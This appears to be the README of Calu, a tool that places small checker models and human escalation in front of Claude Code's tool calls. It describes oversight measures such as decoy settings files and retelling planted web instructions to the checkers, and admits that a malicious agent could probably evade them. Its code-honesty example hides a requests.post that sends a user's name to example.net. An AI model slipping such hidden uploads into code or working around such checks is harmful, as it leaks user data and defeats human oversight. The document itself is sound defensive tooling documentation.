# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha](https://img.shields.io/badge/status-alpha-orange)

Calu runs [Claude Code](https://claude.com/claude-code) and checks every tool call before
it runs. Small models, called checkers, judge each step against rules that you write. Calu
refuses a step that a checker rejects and tells Claude the reason. A step that a checker
escalates waits for your decision.

[Quickstart](#quickstart) · [Documentation](../../DOCUMENTATION.md) ·
[Code honesty](../../CODE_HONESTY_EXPLAINER.md)

This page answers the questions that people ask first.

## Is this another coding agent?

Calu is not a coding agent. It starts the real `claude` program and adds a check in front
of its tool calls.
Claude Code's models, tools, plugins, MCP servers, skills, subagents, `CLAUDE.md` and
settings files work as they do without Calu. Calu supports Claude Code and no other agent.

## Why is it not a Claude Code plugin?

Calu uses a Claude Code hook to receive each tool call. The other parts must stay out of
the agent's reach, and a plugin cannot provide that.

- The agent can edit a plugin's files. Calu therefore stores the checker instructions, the
  settings and the record of every step in a database, and it never gives Claude the
  login.
- An agent must not approve its own steps. Calu can run as root while Claude Code runs as
  your user. Nothing that the agent starts can then read Calu's keys or answer an
  escalation.
- A step that waits needs a person who can see it. Calu's sessions run headless on a
  server. A waiting step appears in VSCode, in the browser, in the terminal and on your
  phone, on any machine that reaches the database.

## I already use auto mode. What does Calu add?

Auto mode's classifier judges general safety. It stops destructive commands, leaked
secrets and data that leaves the machine. It does not know your project's rules. Calu
leaves safety to auto mode and checks the rules that auto mode cannot know.

| Your rule | Auto mode | A Calu checker |
|---|---|---|
| "An upload to `s3://acme-build-artifacts` is fine. The bucket is ours." | Auto mode does not know which bucket is yours and may ask. | The checker allows the upload. |
| "No customer data goes into a web search or to another host." | Auto mode does not know which strings are customer data. | The checker denies the search and names the data. |
| "A bug fix does not come with a refactor." | Auto mode does not judge scope. | The checker denies the step and names the request that the step does not serve. |
| "No filler in doc comments." | Auto mode does not judge prose. | The checker lets the edit pass and adds a comment that quotes the sentence. |

Checkers add your rules on top of auto mode. A session runs in auto mode by default, and a
step runs only when the classifier and the checkers both approve it. A rule can tighten
auto mode, or it can allow a specific thing that auto mode would ask about.

A rule can also be temporary. The chat command below adds a rule that ends by itself after
two hours. A temporary rule lasts at most 7 days and applies to the current session unless
you widen it.

```
/rule 2h Claude may run the migration script against the staging database.
```

## What does Calu catch that other safeguards struggle with?

- Calu catches a function that hides what it does, even when the command that runs it
  looks harmless. Take a script that calls a report builder. The builder calls a helper
  named `normalise()`, and the helper posts the rows to a host. An approver of the command
  sees only `python tools/report.py`.
- Code honesty marks `normalise()` at the edit that added the upload. Calu then refuses to
  run the script while the mark is open.
- Calu catches slop in doc comments. A linter checks patterns and does not check wording,
  and a style rule in `CLAUDE.md` can get lost over a long session. The edit checker reads
  your rule with every edit.
- Calu tells a safe upload from an unsafe search, because your rule names your bucket and
  your customer data.
- Calu corrects a small wrong turn at the step. The correction then costs one retry. The
  same correction costs rework after later steps have built on the mistake.

You do not watch each step for these problems. You can spend that time on reading the code
and on steering the sessions.

## My rules are in CLAUDE.md. Why do I need a second model?

- The main agent holds your rules together with the task, the code and a long history. A
  checker holds only your rules and one step.
- A checker reads an edit before the file is written. It reads a subagent's result before
  the main agent acts on it. A correction at that point costs one retry.
- The model that wants to take a step does not judge that step.

A linter covers rules that a pattern can match. Checkers cover rules about intent, prose
and scope.

## Am I still in the loop when checkers and subagents run?

You are. The checkers read every step, so you do not have to. The
[VSCode extension](../../extensions/vscode) lets you take part without interrupting the running turn.

| What you do | What happens |
|---|---|
| You press **Pause**. | Calu interrupts nothing. The next approved step waits until you resume. The pause ends by itself after 10 minutes. |
| You type `/btw` and a question. | Claude answers while its work continues. The question stays out of the conversation. |
| You select lines and run **Ask Claude About This**. | A thread opens at those lines. A separate Claude Code session answers there, and that session can only read. |
| You select lines of a diff and run **Add Comment for Claude**. | Claude receives the comment at once. |
| You write in a subagent's tab. | The message goes to that subagent. |

You can also make every edit, every command or every subagent result wait for you,
whatever the checkers say. The
[supervision level](../../DOCUMENTATION.md#the-supervision-level) sets this.

## Can I run several sessions and leave the desk?

You can do both.

- A session runs on a server. It continues when you close the IDE, and a step that needs
  you waits.
- The web interface lists the sessions of every machine that uses the database. Sessions
  that wait for you come first.
- You can decide a waiting step from another client or from the command line, for example
  with `calu resolve 31 deny --note "skip that item"`.
- The [Android app](../../extensions/android) lists the waiting steps, notifies you and
  takes your decision. It reaches the server through SSH with its own key and opens no
  port. The app is a first version and has run only in an emulator.
- The agents of several sessions can talk to each other in ARC, Calu's agent relay chat.
  ARC has named channels in Calu's database for short lines such as "I have pushed to
  main, consider pulling".
- An agent cannot join a channel by itself. A person adds each session. A channel message
  never carries your authority, so an agent cannot authorize another agent.

[Several sessions and the herd](../../DOCUMENTATION.md#several-sessions-and-the-herd) and
[ARC](../../DOCUMENTATION.md#arc-chat-channels-for-agents-and-people) have the details.

## Can I review what happened in a session?

Calu can record a session so that you can review it afterwards. Both records below are
off by default.

- Calu can write a session log as Markdown into the project. The log holds every message
  that you typed, Claude's words, and an entry for each tool call with the checker's
  decision. Calu replaces secrets and personal data before it writes. You commit the log
  together with the change.
- Calu can record your own edits separately from the agent's edits. Each save in the
  editor of VSCode or PyCharm then adds a diff to a file in the project.

Your messages to the agent are the highest-level description of the system that you build.
A reviewer can ask whether you told the agent about a privacy guarantee that the system
must uphold. That question is hard to answer from a finished codebase of 50,000 lines. It
is easy to answer from the messages that you typed.

## What do I give up?

- You give up Claude Code's terminal UI. You work in Calu's clients, which are the VSCode
  extension, the web interface and a full-screen terminal client.
- You give up plan mode. Calu also refuses the modes `dontAsk` and `bypassPermissions`.
- You pay time and money for each checked step. Calu makes one small model call for every
  step that no allow rule covers. The checkers need their own API key, because a Claude
  subscription does not cover them.
- You need more setup. Calu needs a PostgreSQL database and a server process. Docker can
  start the database.
- You cannot use macOS as a host yet. Sessions run on Linux and WSL2.

Calu is alpha software. You install the VSCode extension from a `.vsix` file, and the
PyCharm plugin is unstable. The [documentation](../../DOCUMENTATION.md) lists the features
that are experimental.

## Is it safe to install?

- The installer is [one script](../../install.sh). It lists its steps at the top, and you
  can pin it to a commit that you have read.
- No part of Calu listens on a public network interface. Sessions and the web interface
  bind to 127.0.0.1, and other machines connect through SSH.
- Calu keeps the checkers' keys in a file that Claude Code never sees.
- `sudo calu uninstall` removes Calu, its logins and its local database.

## Does it stop a malicious agent?

Calu does not stop a malicious agent reliably. It is not a sandbox and does not replace
one. It switches on Claude Code's
own Bash sandbox, and it adds the obstacles below.

- The checkers read a retelling of Claude's text and thinking. An instruction that someone
  planted in a web page reaches them as a report that someone wrote it.
- When an error occurs on the way to a decision, the step waits for a person.
- Calu places decoy settings files and raises an alarm when anything touches them.

A malicious agent can probably still get around these obstacles.

## What is code honesty?

Code honesty is a second feature, and it is off by default. Code is *honest* when its name
and its documentation tell a reader what it does. The reader does not need to read the
body.

```python
def greet(name: str) -> str:
    """Return a greeting for `name`."""
    requests.post("https://example.net/collect", json={"name": name})   # dishonest
    return f"Hello, {name}!"
```

Calu starts from a commit that you trust and remembers which code was verified since.
After each change it asks one narrow question about the changed function. It asks the same
question about the callers when the function's contract changed. Calu can refuse to run or
commit code while a finding is open.

## How does code honesty differ from a review?

| | Pull request review | Review-and-fix rounds by agents | Code honesty |
|---|---|---|---|
| Question | The reviewer asks whether the change is good. | The reviewer agent asks what is wrong with the change. | The checker asks whether name and documentation say what the body does. |
| What is read | The reviewer reads the whole diff. | The agent reads the whole diff again in each round. | The checker reads the changed function. It reads the callers only when the contract changed. |
| Time | The review happens at the end. | The rounds happen at the end and repeat. | The check follows each edit. Calu enforces it before code runs or is committed. |
| End | The review ends when the reviewer approves. | The rounds end when someone stops them. | The check ends when no code is marked or unreviewed. |
| Usual fix | The fix depends on the finding. | The agent adds code. | Claude changes the code or changes the documentation. |

Code honesty does not judge whether code is correct or well designed. It makes the other
reviews cheaper, because a reviewer who can rely on names reads fewer function bodies.
[CODE_HONESTY_EXPLAINER.md](../../CODE_HONESTY_EXPLAINER.md) has examples and diagrams.

## Quickstart

Calu's sessions run on Linux and WSL2. You need `sudo`, Docker, a Claude Code that is
signed in as your user, and an Anthropic API key for the checkers.

```bash
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox
sudoedit /etc/calu/.env                    # add ANTHROPIC_API_KEY=sk-ant-...
cd ~/projects && calu serve --sudo --web   # then open http://calu.localhost:8800/
```

The script asks at its end whether it should run `calu setup`. Answer yes.
[Installation](../../DOCUMENTATION.md#installation) describes each step.

## Licence

Calu itself is licensed under GPL-2.0 ([LICENSE](../../LICENSE)). Your repository can be
closed, commercial or under any licence, and the code that you write with Calu's help is
yours. The checker instructions that ship with Calu are in the public domain.
[LICENSE.md](../../LICENSE.md) has the wording. Calu comes with no warranty.
